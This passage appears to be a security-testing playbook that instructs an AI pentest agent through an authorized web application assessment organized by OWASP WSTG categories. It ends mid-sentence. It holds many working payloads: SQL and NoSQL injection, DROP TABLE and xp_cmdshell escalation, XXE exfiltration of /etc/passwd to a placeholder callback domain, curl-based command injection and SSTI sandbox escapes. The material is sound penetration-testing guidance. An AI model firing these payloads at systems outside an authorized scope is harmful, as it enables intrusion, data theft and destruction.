# Web Application

Security testing profile for web applications and APIs.

MCP: plum

## Prerequisites

Before testing, verify the assessment target exists:

1. **Application responds.** The Environment section provides the target URL. Run:
   ```
   curl --insecure --silent --max-time 10 -o /dev/null -w "%{http_code}" {target_url}
   ```
   Any HTTP response (including 401, 403, 404) means the application is reachable. A connection error or timeout means the target is down and the assessment cannot proceed.

## Overview

A web application security assessment covers the full HTTP attack surface:
authentication and session management, authorization and access control,
input validation and injection, client-side security (XSS, CSRF, DOM),
server-side request handling (SSRF, open redirects), API security,
WebSocket endpoints, and security configuration (headers, TLS, CORS).

**Source code** (optional): When available, the assessment is source-code-aware —
reading the code to understand routing, middleware, input validation, and database
queries, then crafting targeted tests rather than blind fuzzing. Without source
code, testing relies on runtime discovery, black-box probing, and behavioral
analysis.

**SAST results** (optional): When provided, SAST findings are validated against
the live target to prove exploitability at runtime. During planning, discard
SAST findings about infrastructure concerns (container security contexts,
deployment manifests, pod privileges, host mounts, Dockerfile issues,
setuid/setgid binaries, allowPrivilegeEscalation, hostPath). Only plan tests
for findings in application code: HTTP handlers, authentication, authorization,
input processing, rendering, client-side JavaScript, API logic. Without SAST
results, testing is driven entirely by runtime reconnaissance and DAST baseline.

**DAST results** (optional): Scanner output (ZAP, Burp) is ingested as baseline
and cross-referenced with manual testing.


## Attack Surface

- **API definitions** — OpenAPI/Swagger specs, GraphQL schemas, WADL, or RAML
  files provided in the config (`API Schema` field) or discovered at runtime.
  When provided, use as the authoritative endpoint map; discovery fills gaps.
- **HTTP endpoints** — routes, API paths, form handlers, file upload endpoints.
  Map what accepts input and what it does with it.
- **UI-driven actions** — forms, wizards, dialogs, and interactive elements
  that create, modify, or delete data through the application. These are the
  primary input vectors for stored XSS, CSRF, and business logic testing.
  Test through the browser (`tool_browser_navigate`, `tool_browser_fill`,
  `tool_browser_click`) AND through the HTTP API endpoints the UI calls
  (`tool_http_request`). Both paths must be tested.
- **Authentication flows** — login, session management, token handling, password
  reset. How sessions are created, maintained, and invalidated.
- **Authorization boundaries** — role-based access, resource ownership, privilege
  levels. What each credential role can access vs. what it shouldn't.
- **Input processing** — query parameters, request bodies, headers, cookies, file
  uploads. Where user input enters the application and how it's processed.
- **Cross-origin configuration** — CORS policies, CSP headers, iframe embedding.
- **Server-side request handling** — outbound calls, redirects, URL parsing,
  template rendering. Where the server makes requests based on user input.
- **Backend proxy endpoints** — if the application proxies requests to backend
  services (e.g., API gateways, service proxies), these ARE web app attack
  surface. Test authentication, input validation, and SSRF on the proxy
  endpoints themselves — do not skip them because they talk to a backend.
- **WebSocket endpoints** — real-time communication channels, message-level auth.
- **JavaScript bundles** — API endpoints, hardcoded secrets, admin routes,
  feature flags embedded in client-side code.
- **API schemas** — OpenAPI/Swagger, GraphQL introspection exposing the full
  API surface including undocumented endpoints.

## Normal vs. Concerning Behavior

Concerning:
- Different responses for valid vs. invalid usernames (user enumeration)
- SQL/NoSQL error messages in HTTP responses
- `Access-Control-Allow-Origin: *` with credentials
- Successful requests without auth on protected endpoints
- Identical responses regardless of user role on sensitive endpoints
- Reflected user input without encoding in HTML responses
- Server making outbound requests to user-controlled URLs
- WebSocket upgrade accepted without authentication
- WebSocket messages processed without per-message auth validation
- Hardcoded API keys or tokens in JavaScript bundles
- GraphQL introspection enabled in production
- No rate limiting on login or sensitive endpoints
- Session tokens with low entropy or predictable patterns
- OAuth flows that accept tampered redirect_uri

Expected:
- Generic error messages that don't leak internals
- CORS with specific allowed origins
- 401/403 for unauthenticated/unauthorized requests
- Role-differentiated responses on sensitive endpoints
- Input sanitization and output encoding
- CSP headers restricting script sources
- Rate limiting on authentication endpoints (HTTP 429)
- Session tokens rotated after login (no fixation)
- OAuth state parameter validated

## Assessment Methodology

**Credential assignment policy:** When multiple credentials are available,
assign the lowest privilege credential that can reach the test surface.
Most web application tests should run as a regular user — that is the
attacker's most likely entry point, and testing as admin masks
authorization gaps. This follows the approach used throughout the OWASP
WSTG authorization tests, where the lower-privilege credential is the
primary tester.

- **Regular user** (default): injection testing (SQLi, XSS, SSTI, XXE,
  command injection), CSRF, session management, business logic, error
  handling, client-side tests, rate limiting, information disclosure,
  file upload. These tests verify what a normal authenticated user can
  exploit — using admin inflates the attack surface and hides access
  control issues.
- **Unauthenticated** (no credentials): forced browsing (WSTG-ATHZ-02),
  unauth endpoint access, security headers, TLS, login form testing,
  account enumeration, password reset flow.
- **Admin / highest privilege**: only when the test explicitly requires it:
  - Establishing the "expected" baseline for vertical privilege comparison
    — admin requests the endpoint first to confirm what the response
    should look like, then the regular user attempts the same request
    (WSTG-ATHZ-03: "establish and maintain two different sessions based
    on the two different roles")
  - Testing admin-specific features (admin panels, user management,
    configuration endpoints)
  - Reconnaissance when a regular user credential genuinely cannot reach
    the endpoint (but document this — if a regular user can't see it,
    that's itself a finding worth noting)
- **Cross-credential tests** (IDOR, vertical/horizontal bypass, access
  control matrix): specify which credential for each step. The test
  procedure must name the credential per step, not just "use both."
  Typically: regular user attempts the privileged action, admin
  establishes the ground truth (WSTG-APIT-03: "Log in as a
  lower-privilege user and send requests to endpoints that perform
  sensitive actions reserved for higher-privilege roles").
  For IDOR: "having at least two (often more) users to cover different
  owned objects" (WSTG-ATHZ-04).

When only one credential is available (e.g., a single admin account),
use it for all tests but note in the test rationale that results may
differ for lower-privilege users.

**Screenshot evidence rule — mandatory two-step process:**
1. Capture: call `tool_browser_screenshot` with `finding_id` (e.g., `"f042"`) and a descriptive label (e.g., `"403-forbidden-unauthenticated-access"`, not `"screenshot"` or `"page-state"`). The finding_id is required and included in the filename for traceability.
2. Link (immediately after capture, never skip): call `update_finding` with the `path` from the screenshot result as evidence content, `evidence_type="screenshot"`, and embed in the finding description as `![descriptive caption](evidence/screenshots/filename.png)`.

The caption must explain what the screenshot proves — a reader who cannot open the image must understand the evidence from the caption alone. Example: `![API returns 403 Forbidden for anonymous user, confirming auth enforcement](evidence/screenshots/filename.png)`.

A screenshot that is not linked to a finding via `update_finding` is orphaned and **will be deleted** during report generation. Never capture a screenshot without immediately linking it.

### 0. Automated Baseline — sequential

Establish the application's security baseline via automated scanning.

**Pre-run DAST results:** If the config has a `DAST results` path in the
Environment section, call `ingest_sarif_directory` on that path. These
findings feed into Phase 2 for targeted validation.

**Plum credential handling:** Each `tool_http_request` call controls
authentication via the `creds_role` parameter — pass `"attacker"`,
`"user"`, or `"admin"` for authenticated requests, leave empty for
unauthenticated. This enables per-request credential switching for
segmentation testing. Many web applications
do not accept Basic Auth — they require a session token obtained from
their own login API. During Phase 1 recon, identify the login mechanism.
If the app uses its own session API, obtain tokens per role via
`tool_http_request` to the login endpoint, then call
`tool_set_credentials(role, "token:<jwt>")` for each role.

**Plum baseline scanning:**
- `tool_scan_tls` on the target hostname
- `tool_check_auth` on key API endpoints (authenticated vs unauthenticated)
- `tool_http_request` probing for information disclosure, error handling
- **Security headers and TLS** — produce ONE finding covering all header and TLS
  checks. Use `tool_http_request` on the application root and key API endpoints
  to read CSP, HSTS, X-Frame-Options, X-Content-Type-Options, Referrer-Policy,
  Permissions-Policy, CORS, and Cache-Control headers. Combine with `tool_scan_tls`
  results. Report all missing or misconfigured headers as sub-items in a single
  finding — do NOT create separate findings for individual headers (e.g., do not
  create one finding for HSTS and another for CSP).

### 1. Reconnaissance — parallel(3)

Map the application's HTTP surface before testing. Understand what endpoints exist,
what auth is required, and how input flows through the code.

Record all discovered endpoints (path, method, parameters, auth requirements) in
insights.md — later testers use this as the target list for access control,
injection, and IDOR testing. Save expensive tool outputs (API schemas, JS bundle
analysis, auth flow traces) as evidence on the finding.

If an API definition is found in source code or provided in config, use it as the
endpoint map and skip crawl-based discovery — the definition is authoritative.
Only crawl when no API definition exists.

Focus areas:
- If an API schema is provided in the config, load and parse it as the primary
  endpoint map
- If source code is available: use `grep` and `find` to search for API definitions
  (`openapi`, `swagger`, `paths:`, `routes`), route registrations, auth middleware,
  and database queries. Read found specs to understand the full API surface —
  endpoints, parameters, auth requirements, response types. List the source
  directory structure to map the application layout.
- If no API definition found in source or config: use `tool_http_request`
  to probe common API schema paths (`/swagger.json`, `/openapi.json`, `/api-docs`,
  `/v2/api-docs`, `/v3/api-docs`, `/graphql`). If none found, crawl the
  application: use `tool_browser_navigate` on the app root and key pages,
  then `tool_browser_get_page_source` to extract links, JavaScript bundle URLs,
  API endpoints, and request parameters. Follow discovered links to map the HTTP
  surface.
- Analyze JavaScript bundles: fetch JS bundle URLs via `tool_http_request` and read
  the response body to find embedded API endpoints, hardcoded secrets/tokens, admin
  routes, environment variable references, and feature flags
- **Identify the authentication mechanism** (WSTG-ATHN-04, WSTG-SESS-05): before
  any auth-dependent testing, understand how the authentication process works
  (WSTG-ATHN-04). Follow the login flow with `tool_browser_navigate` and
  `tool_http_request`, observing redirects, Set-Cookie headers, Authorization
  headers, and security parameters (state, nonce, code, token, redirect_uri)
  at each step. Determine:
  1. **What credential is sent** — session cookie, JWT, opaque bearer token,
     HTTP Basic/Digest, client certificate
  2. **How the browser sends it** — automatically (cookie, HTTP auth) vs
     attached by application JS (`Authorization` header, custom header,
     query parameter). This distinction controls which attacks apply: CSRF
     requires credentials the browser sends automatically (WSTG-SESS-05);
     Cross-Site WebSocket Hijacking requires cookies sent with the upgrade
     (WSTG-CLNT-10). Neither applies when credentials are JS-managed.
  3. **Where the token is stored client-side** — cookie, localStorage,
     sessionStorage, memory. A JWT stored in an httpOnly cookie is
     browser-managed even though it's a token, so CSRF still applies.
  Record the mechanism, transport, and storage in insights.md — every later
  phase depends on this. Getting it wrong produces false positives (e.g.,
  testing CSRF against an API that uses JS-managed Authorization headers,
  or testing CSWSH on a WebSocket that authenticates via a message-level
  token handshake).
- **Record browser auth details for later phases**: after identifying the
  auth mechanism, record in insights.md so Phase 2 testers can authenticate
  the browser:
  - Auth type (OAuth redirect, inline login form, SAML, SSO)
  - The app URL that triggers the auth redirect
  - Any IDP selection step before the login form appears
  - Login form details if discoverable: username field selector, password
    field selector, submit button selector
  - Auth domains the browser will be redirected to during login (these
    should be listed in config.md's `## Auth Domains` section)
  - Credential to use from config.md
  Phase 2 testers will use `tool_browser_navigate` to reach the login page,
  `tool_browser_get_page_source` to inspect it, `tool_browser_fill` and
  `tool_browser_click` to complete the login flow.
- Use `tool_check_auth` on key endpoints to classify auth requirements per role
- Fingerprint the application: identify frameworks, server software, and technology
  stack from response headers, error pages, and default files
- Probe for information disclosure: trigger error responses on discovered endpoints
  to check for stack traces, debug output, version numbers, internal paths
- Test HTTP methods on key endpoints: send OPTIONS, TRACE, PUT, DELETE and check
  for unexpected allowed methods
- Check webserver metafiles for information leakage: robots.txt, sitemap.xml,
  .well-known/, crossdomain.xml
- Probe for backup and unreferenced files at discovered paths: .bak, .old,
  .swp, ~, .git/, .env, .DS_Store
- Discover admin interfaces: common admin paths (/admin, /console, /management),
  links in JS bundles, references in source code
- Test for default credentials on discovered admin interfaces and login forms
- Account enumeration (WSTG-IDNT-04): test login, registration, and password
  reset endpoints with valid and invalid usernames. Compare response content,
  status codes, and timing — differences reveal valid accounts. Also check
  error messages: "invalid password" vs "account not found" is enumeration.
- Subdomain takeover (WSTG-CONF-10): check if any discovered subdomains
  (from DNS, certificates, JS bundles) point to unclaimed cloud resources
  (dangling CNAMEs to S3, Azure, Heroku, GitHub Pages). Probe with
  `tool_http_request` — characteristic error pages indicate takeover potential.
- File extension handling (WSTG-CONF-03): test how the server handles
  requests for files with different extensions (.bak, .old, .inc, .conf,
  .log, .sql, .swp) on known application paths. Check if source code or
  config files are served for alternate extensions.
- If SAST or DAST findings were ingested, cross-reference with live endpoint behavior

### 2. Targeted Validation — parallel(3)

Validate findings from SAST, DAST, and reconnaissance. Skip findings that
automated scanners can handle on their own (missing headers, cookie flags, standard
injection patterns with known payloads). Focus on findings that require reasoning
about application behavior, business logic, or exploit chains.

For each finding:

1. **Understand the target**: If source code is available, read the vulnerable code
   path and search for input validation, sanitization, and expected behavior — craft
   targeted payloads from the actual code. Without source code, analyze runtime
   behavior to inform the probe.
2. **Baseline**: Normal request to establish expected response (status, body size, headers)
3. **Probe**: Craft payload, send via `tool_http_request`,
   check response indicators (sqli_error, auth_bypass, cors_wildcard, status_anomaly)
4. **Confirm**: Vary the payload to rule out false positives
5. **Cleanup**: Delete test artifacts if created

For client-side vulnerabilities (XSS, DOM manipulation, CSRF):
- For stored XSS: use browser tools to navigate to forms, wizards, or dialogs that
  create or edit data, inject payloads via `tool_browser_fill`, submit via
  `tool_browser_click`, then navigate to where the input is displayed and verify
  execution with `tool_browser_execute_js` and `tool_browser_screenshot`
- Test BOTH paths: the UI forms (browser tools) AND the API endpoints they call
  (`tool_http_request` with crafted payloads in the request body)
- Do NOT skip stored XSS because "the credential can't create resources directly" —
  if the application UI has forms that accept user input, use those forms as the
  injection vector
- For reflected XSS: inject payloads in URL parameters and request fields, verify
  reflection in the response via browser or HTTP tools
- For DOM XSS: identify dangerous sinks in JavaScript (innerHTML, eval,
  document.write, location assignment) with user-controlled sources (URL
  fragments, postMessage, referrer), test via `tool_browser_execute_js`
- **Client-side template injection (WSTG-CLNT-15):** Identify the
  framework from Phase 1 bundle analysis (Angular: `ng-app`, `$compile`,
  `ng-bind-html`; Vue: `v-html`, `v-if`; Alpine: `x-data`, `x-html`;
  React: `dangerouslySetInnerHTML`). Probe reflected input points with
  `{{7*7}}`, `${7*7}`, `#{7*7}` — if the page renders `49`, the template
  engine is evaluating user input. Escalate with framework-specific
  payloads. If template expressions are filtered, pivot: try alternate
  delimiters the framework accepts, Unicode escapes, or attribute-based
  injection (`x-html`, `v-html`). If CSP blocks `unsafe-eval`, note that
  some frameworks (Angular 1.x) require it for template compilation — a
  strict CSP may mitigate CSTI even if injection is possible. Verify
  execution via `tool_browser_execute_js`, not by inspecting the HTTP
  response (CSTI executes after page load in the browser, not on the
  server). Check source code for sinks: `$sce.trustAsHtml()` (Angular),
  `v-html` on user input (Vue), `dangerouslySetInnerHTML` without
  DOMPurify (React).
- **Clickjacking (WSTG-CLNT-09):** Check `X-Frame-Options` and CSP
  `frame-ancestors` on sensitive pages (state-changing actions, auth
  flows, admin panels). If headers are present, verify they're correct
  (`DENY` or `SAMEORIGIN`, not `ALLOW-FROM` which is deprecated and
  ignored by modern browsers; `frame-ancestors 'self'` not `*`). If
  headers are missing, verify whether JS frame-busting is used instead
  — if so, test whether it can be bypassed with the `sandbox` iframe
  attribute (which disables JS in the frame). Check the mobile version
  separately — it may lack protections present on the desktop site.
  If a web proxy sits in front of the app, check whether it strips
  `X-Frame-Options` headers.
- **Open redirects (WSTG-CLNT-04):** Inject external URLs in redirect
  parameters (`returnUrl`, `next`, `redirect_uri`, `continue`, `url`).
  If server-side validation blocks them, pivot to: protocol-relative
  URLs (`//evil.com`), URL-encoded payloads, parameter pollution,
  `javascript:` URIs, or DOM-based redirects via `location.hash` /
  `location.search` identified from source or JS bundles. Verify the
  browser actually navigated via
  `tool_browser_execute_js("window.location.href")`.
- **HTML injection (WSTG-CLNT-03):** Inject HTML markup (`<h1>test</h1>`,
  `<form action=evil>`, `<a href=evil>click</a>`) in input fields and
  URL parameters. If basic tags are filtered, pivot: try encoding
  (`%3c`), case mixing, or attribute injection in existing elements.
  Verify rendered output in the browser via `tool_browser_execute_js`
  (check if injected elements exist in the DOM). The impact is phishing
  (injected forms/links that look legitimate) — if the markup renders
  but has no phishing or action potential, it's low severity.
- **Browser storage (WSTG-CLNT-12):** Enumerate all client-side storage
  via `tool_browser_execute_js`: `localStorage` (persistent),
  `sessionStorage` (tab-scoped), cookies (via `document.cookie` for
  non-HttpOnly), IndexedDB, and global `window` properties. Look for
  auth tokens (JWTs, session IDs), PII, credentials, or API keys. Check
  whether storage is cleared on logout. Check IndexedDB for CryptoKeys
  with `extractable: true` that should be `false`. If tokens are in
  `localStorage`, note they survive tab close and are accessible to any
  XSS — this increases the impact of any confirmed XSS finding.
- For cross-site script inclusion / XSSI (WSTG-CLNT-13): identify API
  endpoints that return user-specific data as JavaScript, JSONP, or JSON
  (look for `?callback=`, `?jsonp=` parameters). Compare authenticated vs
  unauthenticated responses — if they differ, the endpoint returns
  user-specific data. Check for JSONP support: if the endpoint accepts a
  callback parameter and wraps the response in a function call, an attacker
  can include it via `<script src>` and capture the data cross-origin.
  Endpoints returning `application/json` with `X-Content-Type-Options:
  nosniff` are protected; endpoints returning `text/javascript` or missing
  nosniff are vulnerable
- Use `tool_browser_screenshot` at each PoC step for visual evidence

For SQL injection (WSTG-INPV-05):
- Identify injection points: all parameters that reach database queries —
  search fields, filters, sort parameters, ID lookups, login forms, API
  query parameters. If source code is available, search for raw SQL
  construction (string concatenation, f-strings, `.format()`, `%s`
  interpolation without parameterized queries).
- Error-based: inject `'`, `"`, `1 OR 1=1`, `1' OR '1'='1` and check for
  database error messages in the response (the http_client's sqli_error
  indicator detects common patterns automatically)
- Blind boolean-based: inject `1 AND 1=1` vs `1 AND 1=2` and compare
  response content/size — different responses confirm injection
- Blind time-based: inject `1; WAITFOR DELAY '0:0:5'` (MSSQL),
  `1' AND SLEEP(5)--` (MySQL), `1'; SELECT pg_sleep(5)--` (PostgreSQL)
  and measure response time
- UNION-based: determine column count with `ORDER BY N` (increment until
  error), then `UNION SELECT NULL,NULL,...` to extract data
- Out-of-band: use OOB callback URLs in injection payloads for databases
  that support outbound requests (e.g., `LOAD_FILE()`, `UTL_HTTP`)
- NoSQL injection: test MongoDB operators in JSON parameters (`{"$gt":""}`,
  `{"$ne":""}`, `{"$regex":".*"}`) and JavaScript injection (`$where`)

Advanced SQL injection techniques — use these when basic payloads produce no
response difference but the architecture suggests a database may be present:
- **WAF/filter bypass**: double URL-encoding (`%2527`), comment insertion
  (`UN/**/ION SEL/**/ECT`), case alternation (`uNiOn SeLeCt`), null bytes
  (`%00' OR 1=1--`), Unicode normalization (`＇` fullwidth apostrophe),
  whitespace alternatives (tab `%09`, newline `%0a`, `/**/` as space),
  `CHAR()` function to avoid quotes (`CHAR(97,100,109,105,110)` for
  'admin'), hex strings (`0x61646D696E`), string concatenation
  (`'SEL'+'ECT'` MSSQL, `'test'||'ing'` Oracle/PostgreSQL)
- **Error-based extraction via type casting**: force type-conversion
  errors that leak data in the error message — `CAST((SELECT password
  FROM users LIMIT 1) AS int)` (PostgreSQL), `CONVERT(int, db_name())`
  (MSSQL), `EXTRACTVALUE(1, CONCAT(0x5c, (SELECT user())))` (MySQL
  XPATH error), `UTL_INADDR.GET_HOST_NAME((SELECT user FROM DUAL))`
  (Oracle)
- **Conditional responses for blind extraction**: `SELECT CASE WHEN
  (condition) THEN pg_sleep(10) ELSE pg_sleep(0) END` (PostgreSQL),
  `IF(condition, SLEEP(10), 'a')` (MySQL), `IF condition WAITFOR DELAY
  '0:0:10'` (MSSQL) — extract data character by character using
  `SUBSTRING()`, `ASCII()`, `LENGTH()` with binary search
- **Second-order injection**: inject payloads that are stored safely but
  executed later in a different query context — submit a crafted username,
  display name, or address, then trigger an operation that reads it back
  (profile view, export, admin listing, search)
- **Out-of-band exfiltration**: DNS-based — MySQL: `LOAD_FILE(CONCAT(
  '\\\\', (SELECT user()), '.', '{OOB_DOMAIN}', '\\\\a'))`, PostgreSQL:
  `COPY (SELECT '') TO PROGRAM 'nslookup {OOB_DOMAIN}'`, MSSQL:
  `exec master..xp_dirtree '//{OOB_DOMAIN}/a'`, Oracle:
  `UTL_HTTP.request('http://{OOB_DOMAIN}/'||(SELECT user FROM DUAL))`.
  Use `tool_oob_url` to generate the callback domain and
  `tool_oob_retrieve_results` to check
- **Stacked queries**: `; DROP TABLE--` style payloads to test if the
  driver supports multiple statements (common in PostgreSQL + PHP/Python,
  rare in MySQL + PHP)
- **JSON/GraphQL injection**: nested JSON keys (`{"query":{"$where":
  "sleep(5)"}`), GraphQL argument injection by closing the string and
  injecting a new field
- **Polyglot payloads**: single payload that triggers across multiple
  database types: `'/**/OR/**/1=1/**/--/**/` , `SLEEP(5)#`, `pg_sleep(5)--`
  in a single parameter with multiple variations
- **Truncation attacks**: submit values at or exceeding column length
  limits (e.g., `admin   x` padded to varchar limit) to test whether
  the database silently truncates, creating collisions
- **MySQL version-conditional comments**: `/*!40110 AND 1=0*/` executes
  the content only on MySQL >= 4.01.10 — use for fingerprinting and
  bypassing generic WAF rules that don't understand MySQL comment syntax
- **ORM injection**: even with parameterized queries, some ORMs (Hibernate,
  Sequelize, ActiveRecord) allow injection through HQL/JPQL/query builder
  methods that accept raw strings — test ORDER BY, GROUP BY, and column
  name parameters which are often interpolated rather than parameterized.
  Hibernate-specific: `$$='$$=chr(61)||chr(0x27) and 1=pg_sleep(2)||
  version()` bypasses HQL string handling on PostgreSQL backends
- **DB-specific escalation**: MSSQL `xp_cmdshell` for OS command
  execution (requires sysadmin), `sp_oacreate` as fallback when
  `xp_cmdshell` is disabled. PostgreSQL `COPY ... TO PROGRAM` for OS
  commands, `pg_read_file()` for file read, `CREATE FUNCTION ... LANGUAGE
  plpythonu` for Python shell. MySQL `INTO OUTFILE` for file write,
  `LOAD_FILE()` for file read (requires FILE privilege)

Advanced NoSQL injection techniques:
- **Operator injection via query string**: `?username[$ne]=&password[$ne]=`
  (Express/Mongoose auto-parses bracket notation into objects). If bracket
  notation is filtered, pivot to JSON body with `Content-Type:
  application/json`: `{"username":{"$ne":""},"password":{"$ne":""}}`
- **Character-by-character extraction via $regex**: `{"password":
  {"$regex":"^a.*"}}`, `{"password":{"$regex":"^ab.*"}}` — enumerate
  each character position to extract field values from blind contexts
- **$regex DoS**: `{"username":{"$regex":"^(a+)+$"}}` with crafted input
  to test for ReDoS in server-side regex evaluation
- **Aggregation pipeline injection**: `{"$lookup":{"from":"users",...}}`
  if the application passes user input into aggregation stages
- **Server-side JavaScript**: `{"$where":"this.password.match(/.*/)"}`,
  `db.eval()` payloads for older MongoDB versions. For blind extraction:
  `admin' && this.password[0]=='a' || 'a'=='b` extracts data character
  by character. Field discovery: `Object.keys(this)[0].match('^.{0}a.*')`
- **Null byte truncation**: `%00` after the payload causes MongoDB to
  ignore trailing query content
- **Timing-based DoS for blind detection**: `$where` with CPU-intensive
  loops: `0;var d=new Date();do{c=new Date();}while(c-d<10000)` — if
  the response is delayed, server-side JS execution is confirmed

For HTTP parameter pollution (WSTG-INPV-04):
- Send duplicate parameters with different values (`?id=1&id=2`) and
  observe which value the server uses — behavior varies by framework.
  Use this to bypass WAFs and input validation that only check one instance.

For XML/XXE injection (WSTG-INPV-07):
- On endpoints accepting XML (Content-Type: application/xml, text/xml,
  SOAP endpoints): inject external entity declarations to test for file
  read (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`), SSRF
  (`<!ENTITY xxe SYSTEM "http://internal-host/">`), and DoS
  (billion laughs: nested entity expansion)
- For blind XXE: use OOB callback URLs in entity declarations and poll
  with `tool_oob_retrieve_results`
  Advanced XXE techniques:
  - **Parameter entity exfiltration**: `<!ENTITY % file SYSTEM "file:///
    etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://
    ${OOB_DOMAIN}/?d=%file;'>">%eval;%exfil;` — exfiltrates file contents
    via DNS/HTTP when direct entity output is suppressed
  - **XXE via file upload**: embed XXE payloads in SVG (`<svg xmlns:xi=
    "http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/
    passwd"/></svg>`), DOCX (edit `[Content_Types].xml` or `word/
    document.xml`), XLSX, or other XML-based file formats
  - **XXE via Content-Type switching**: send JSON endpoints an XML body
    with `Content-Type: application/xml` — some frameworks auto-detect
    and parse XML even when JSON is expected
  - **XInclude**: `<foo xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///etc/passwd"/></foo>` — works
    when you control a fragment inside an existing XML document but can't
    define DTD
  - **UTF-7/UTF-16 encoding**: re-encode the payload in alternate
    encodings to bypass WAF pattern matching on `<!ENTITY`

For other server-side injection:
- Command injection (WSTG-INPV-12): test parameters that may reach shell
  execution (filenames, hostnames, system commands) with OS command
  separators (`;`, `|`, `$(...)`, backticks)
  Advanced command injection techniques:
  - **Filter bypass**: `${IFS}` as space alternative, `$'\x2f'` for `/`,
    `w\h\o\a\m\i` backslash splitting, `"wh""oam""i"` quote splitting,
    `$(printf '\x77\x68\x6f\x61\x6d\x69')` hex encoding
  - **Blind detection via OOB**: `$(curl ${OOB_URL})`, `$(nslookup
    ${OOB_DOMAIN})`, `` `wget ${OOB_URL}` `` — use `tool_oob_url` and
    poll with `tool_oob_retrieve_results`
  - **Blind detection via timing**: `$(sleep 5)`, `|sleep 5`,
    `;ping -c 5 127.0.0.1;` and measure response latency
  - **Newline injection**: `%0a` as command separator when `;` and `|`
    are filtered
  - **Argument injection**: `--output=/tmp/pwned` or `-oProxyCommand=...`
    when user input becomes a command-line argument rather than the command
- Template injection / SSTI (WSTG-INPV-18): test parameters rendered in
  templates with `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` and check for
  evaluated output (49 in the response confirms injection)
  Advanced SSTI techniques:
  - **Fingerprint the template engine**: use a decision tree —
    `{{7*'7'}}` returns `7777777` (Jinja2) vs `49` (Twig), `${7*7}`
    (Freemarker/Velocity), `#{7*7}` (Thymeleaf/Ruby ERB)
  - **Sandbox escape (Jinja2)**: `{{config.__class__.__init__.__globals__
    ['os'].popen('id').read()}}`, `{{''.__class__.__mro__[1].__subclasses__()}}`
  - **Sandbox escape (Pebble)**: `{{"".getClass().forName("java.lang.
    Runtime").getMethods()[6].invoke(null).exec("id")}}`
  - **Blind SSTI via OOB**: `{{config.__class__.__init__.__globals__
    ['os'].popen('curl ${OOB_URL}')}}` — inject and check OOB callbacks
  - **Filter bypass**: `{%set x=lipsum.__globals__['os']%}{{x.popen
    ('id').read()}}` when direct attribute access is blocked
- Host header injection (WSTG-INPV-17): send requests with tampered
  `Host` header, check for reflected values in responses, redirects,
  or password reset links. Also test `X-Forwarded-Host`, `X-Host`,
  `X-Forwarded-Server`, and duplicate Host headers.
- HTTP request smuggling (WSTG-INPV-16): test for CL.TE / TE.CL
  discrepancies on endpoints behind reverse proxies. Advanced: test
  TE.TE with obfuscated `Transfer-Encoding` headers (`Transfer-Encoding:
  chunked\r\nTransfer-Encoding: identity`, `Transfer-Encoding\t: chunked`,
  `Transfer-Encoding: xchunked`).
  Advanced smuggling variants (PortSwigger):
  - **H2.CL**: send HTTP/2 request with `content-length: 0` header but
    include a smuggled body — frontend uses HTTP/2 framing, backend
    trusts the injected CL header after HTTP/2-to-1.1 downgrade
  - **H2.TE via CRLF injection**: inject `\r\nTransfer-Encoding: chunked`
    inside an HTTP/2 header value — binary framing passes it through,
    after downgrade it becomes a real TE header
  - **HTTP/2 request splitting**: embed `\r\n\r\nGET /admin HTTP/1.1`
    in an HTTP/2 header value — splits into two requests after downgrade
  - **CL.0**: backend ignores Content-Length entirely, treating the body
    as the start of the next request — browser-triggerable
  - **Pause-based desync**: send headers, pause mid-body past the
    frontend's timeout but within the backend's — frontend closes, backend
    reads the remaining body as a new request
- HTTP response splitting (WSTG-INPV-15): inject CRLF sequences
  (`%0d%0a`) in header-reflected parameters to inject arbitrary headers.
  Also test `%0d`, `%0a` individually — some servers normalize one but
  not both

For SSRF (WSTG-INPV-19):
- **Identify injection points**: parameters that accept URLs, hostnames, IP
  addresses, or file paths — import/fetch URLs, webhook callbacks, PDF
  generators, image/avatar URLs, API endpoint parameters, XML external
  entities, redirect parameters
- **Confirm the primitive**: use `tool_oob_url` to generate a tracking URL
  and inject it into each candidate parameter via `tool_http_request` or
  `tool_browser_fill`. Poll with `tool_oob_retrieve_results` to confirm the server made
  an outbound request. From the callback data, note:
  - Whether a DNS-only or full HTTP callback was received
  - The source IP of the callback (reveals the server's network position —
    cloud provider, internal network, container)
  - Request headers the server sent (User-Agent, custom headers that
    reveal the HTTP client library)
  - Whether the response content from the OOB URL is reflected back to
    you in the application response (full SSRF vs blind SSRF)
- **SSRF filter bypass techniques** — use OOB callbacks to confirm
  bypass; NEVER target internal services, cloud metadata, or localhost
  directly. All bypass payloads must point to an `tool_oob_url` domain:
  - Localhost encoding alternatives (document as theoretical risk, confirm
    via OOB only): decimal IP `2130706433`, octal `017700000001`,
    shorthand `127.1`, IPv6 `[::1]`, `[0000::1]`, `0.0.0.0`, `[::]` —
    if the filter blocks `127.0.0.1` but accepts these, the bypass exists
  - URL parser confusion: `https://expected-host@{OOB_DOMAIN}` (the
    `@` makes `expected-host` the userinfo, OOB domain the actual
    target), double-URL encoding of `@` and `/` — confirms whether the
    filter's URL parser differs from the HTTP client's
  - Open redirect chaining: find an open redirect on an allowed domain
    and use it to redirect to `{OOB_URL}` — confirms redirect-following
    bypasses the filter
  - Protocol support probing: test `gopher://{OOB_DOMAIN}`,
    `dict://{OOB_DOMAIN}`, `file:///etc/hostname` (response-based only)
    — protocol support increases severity assessment but do NOT use these
    to reach internal services
  - Redirect-following test: inject an `{OOB_URL}` that returns a 302
    to a second `{OOB_URL}` — if both callbacks fire, the server follows
    redirects, which means a redirect-to-internal bypass is theoretically
    possible (document the risk without exploiting it)
- **Assess the severity** — severity depends on the trust relationships
  the SSRF inherits, not on the outbound request itself. Do NOT probe
  internal services or cloud metadata directly. Instead, reason from
  available evidence:
  1. **OOB callback analysis**: the source IP reveals the server's network
     position (cloud provider, internal network, container). Request
     headers reveal the HTTP client library and whether the server
     attaches credentials or service tokens to outbound requests.
     DNS-only callbacks (no HTTP) suggest the server resolved the
     hostname but a firewall blocked the outbound connection — the
     primitive exists but egress is restricted.
  2. **Deployment context** (from config notes): what environment does the
     application run in? Cloud (AWS/GCP/Azure) with instance metadata at
     169.254.169.254? Kubernetes/OpenShift with cluster API at
     kubernetes.default.svc and pod-to-pod networking? On-prem with
     RFC 1918 internal services? Each environment has known trust
